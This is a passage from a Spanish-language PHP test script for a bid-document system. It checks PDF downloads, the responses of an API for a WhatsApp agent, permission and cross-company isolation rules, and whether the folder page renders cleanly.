check($desc['status'] === 200 && str_starts_with($desc['cuerpo'], '%PDF'), 'el equipo lo descarga con su sesión' . ($desc['status'] === 200 && str_starts_with($desc['cuerpo'], '%PDF') ? '' : ' [' . $desc['status'] . ' ' . substr($desc['cuerpo'], 0, 200) . ']'));

seccion('API para el agente de WhatsApp (documentos_oferta.php)');
$keyLeer = emitirApiKey($cebra['id'], 'agente', ['cuentas:leer'], $ana['id']);
$resp = api('documentos_oferta.php', $keyLeer, ['get' => ['codigo' => '9991-12-LE26']]);
$d = $resp['data'] ?? [];
check(($resp['ok'] ?? false) && $d['validacion_disponible'] === true && in_array('Boleta de garantía de seriedad de la oferta', $d['vencidos'] ?? [], true),
    'la API dice qué documento está vencido');
check(in_array('Declaración jurada de ausencia de conflicto de intereses', $d['cubiertos'] ?? [], true) && isset($d['resumen']['faltan']),
    'la API dice qué requisito quedó cubierto y cuántos faltan');
$citas = [];
array_walk_recursive($d, static function ($v, $k) use (&$citas): void { if ($k === 'cita') { $citas[] = (string) $v; } });
check($citas && max(array_map('mb_strlen', $citas)) <= 200 && !preg_match('/"(texto_extraido|texto)":"[^"]{300,}/u', json_encode($d, JSON_UNESCAPED_UNICODE)),
    'la API cita fragmentos cortos como motivo, pero no expone el texto extraído completo');
$keySin = emitirApiKey($cebra['id'], 'sin permiso', ['oportunidades:leer']);
check((api('documentos_oferta.php', $keySin, ['get' => ['codigo' => '9991-12-LE26']])['ok'] ?? true) === false, 'sin cuentas:leer, la API rechaza');
$keyOtra = emitirApiKey($otra['id'], 'agente otra', ['cuentas:leer'], $zoe['id']);
$dOtra = api('documentos_oferta.php', $keyOtra, ['get' => ['codigo' => '9991-12-LE26']])['data'] ?? [];
check(($dOtra['requisitos'] ?? null) === [] && ($dOtra['vencidos'] ?? null) === [], 'por API, otra empresa no ve los documentos de la carpeta ajena');

seccion('Panel: la carpeta muestra la validación');
$p = pagina('oferta.php', $ana['id'], ['get' => ['codigo' => '9991-12-LE26']]);
check($p['status'] === 200 && !preg_match('/(Warning|Notice|Deprecated|Fatal error)\b/', $p['cuerpo']), 'la carpeta de oferta carga sin avisos');
check(str_contains($p['cuerpo'], 'Requisito que acredita') && str_contains($p['cuerpo'], 'name="vence"') && str_contains($p['cuerpo'], 'Documento vencido')
    && str_contains($p['cuerpo'], 'SHA-256'), 'muestra el formulario de subida con requisito y vencimiento, la situación de cada requisito y la huella');

array_map('unlink', glob("$dir/*"));
@rmdir($dir);
terminar();
